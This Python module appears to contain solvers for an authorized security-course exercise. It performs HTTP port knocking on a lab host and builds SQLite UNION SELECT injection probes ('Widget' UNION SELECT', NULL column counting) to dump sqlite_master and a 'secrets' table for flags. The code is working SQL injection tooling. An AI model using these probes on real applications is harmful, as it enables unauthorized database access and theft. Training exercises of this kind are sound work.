"""Authorized-course HTTP, SQLite UNION, and port-knocking solvers."""

from __future__ import annotations

import configparser
import time
from collections.abc import Callable
from dataclasses import dataclass

from .common import find_flags


@dataclass(frozen=True)
class KnockSequence:
    """Timing and ordering parsed from a knockd section."""

    ports: tuple[int, ...]
    sequence_timeout: float
    command_timeout: float


@dataclass(frozen=True)
class HTTPResult:
    """A bounded request result with scraped flags."""

    status: int
    body: bytes
    elapsed: float

    @property
    def flags(self) -> list[str]:
        return find_flags(self.body)


def parse_knockd_config(text: str, section: str = "openflag") -> KnockSequence:
    """Parse sequence, seq_timeout, and cmd_timeout without shell execution."""
    parser = configparser.ConfigParser(interpolation=None)
    parser.read_string(text)
    if section not in parser:
        raise ValueError(f"missing knockd section {section}")
    values = parser[section]
    try:
        ports = tuple(int(port.strip()) for port in values["sequence"].split(","))
        sequence_timeout = float(values["seq_timeout"])
        command_timeout = float(values["cmd_timeout"])
    except (KeyError, ValueError) as error:
        raise ValueError("invalid knockd sequence or timeout") from error
    if not ports or any(not 1 <= port <= 65535 for port in ports):
        raise ValueError("invalid knock port")
    if sequence_timeout <= 0 or command_timeout <= 0:
        raise ValueError("knock timeouts must be positive")
    return KnockSequence(ports, sequence_timeout, command_timeout)


def port_knock(
    base_url: str,
    ports: tuple[int, ...] | list[int],
    flag_path: str = "/flag",
    knock_template: str = "/knock/{port}",
    timeout: float = 3.0,
) -> HTTPResult:
    """Knock sequentially and immediately request the flag on one lab host."""
    import requests

    if not ports:
        raise ValueError("empty port-knock sequence")
    start = time.monotonic()
    with requests.Session() as session:
        for port in ports:
            path = knock_template.format(port=port)
            response = session.get(base_url.rstrip("/") + path, timeout=timeout)
            response.raise_for_status()
        result = session.get(base_url.rstrip("/") + flag_path, timeout=timeout)
    return HTTPResult(result.status_code, result.content, time.monotonic() - start)


class SQLiteUnionOracle:
    """A transport-independent UNION SELECT probe builder."""

    def __init__(self, query: Callable[[str], str], prefix: str = "Widget' UNION SELECT ", suffix: str = "--"):
        self.query = query
        self.prefix = prefix
        self.suffix = suffix

    def select(self, expressions: list[str]) -> str:
        """Run one UNION SELECT with caller-supplied SQL expressions."""
        if not expressions or any(";" in expression for expression in expressions):
            raise ValueError("expected one or more single-statement expressions")
        return self.query(self.prefix + ", ".join(expressions) + self.suffix)

    def discover_column_count(
        self,
        accepted: Callable[[str, str], bool],
        maximum: int = 12,
    ) -> int:
        """Find a UNION width using a caller-provided acceptance comparison."""
        if maximum <= 0:
            raise ValueError("maximum must be positive")
        for count in range(1, maximum + 1):
            response = self.select(["NULL"] * count)
            if accepted(response):
                return count
        raise ValueError("no UNION column count was accepted")


class CatalogueSolver:
    """The advanced Catalogue exercise as explicit, reviewable SQL steps."""

    def __init__(self, base_url: str, timeout: float = 5.0):
        self.base_url = base_url.rstrip("/")
        self.timeout = timeout

    def search(self, query: str) -> str:
        import requests

        response = requests.get(self.base_url + "/search", params={"q": query}, timeout=self.timeout)
        response.raise_for_status()
        return response.text

    def schema(self) -> str:
        """Read SQLite table definitions through the vulnerable two-column API."""
        return SQLiteUnionOracle(self.search).select(
            ["name", "sql FROM sqlite_master WHERE type='table'"]
        )

    def read_flag(self) -> list[str]:
        """Read the exercise's secrets table and extract flag-shaped values."""
        response = SQLiteUnionOracle(self.search).select(["id", "flag FROM secrets"])
        flags = find_flags(response)
        if not flags:
            raise ValueError(f"no flag found in secrets response: {response[:500]}")
        return flags
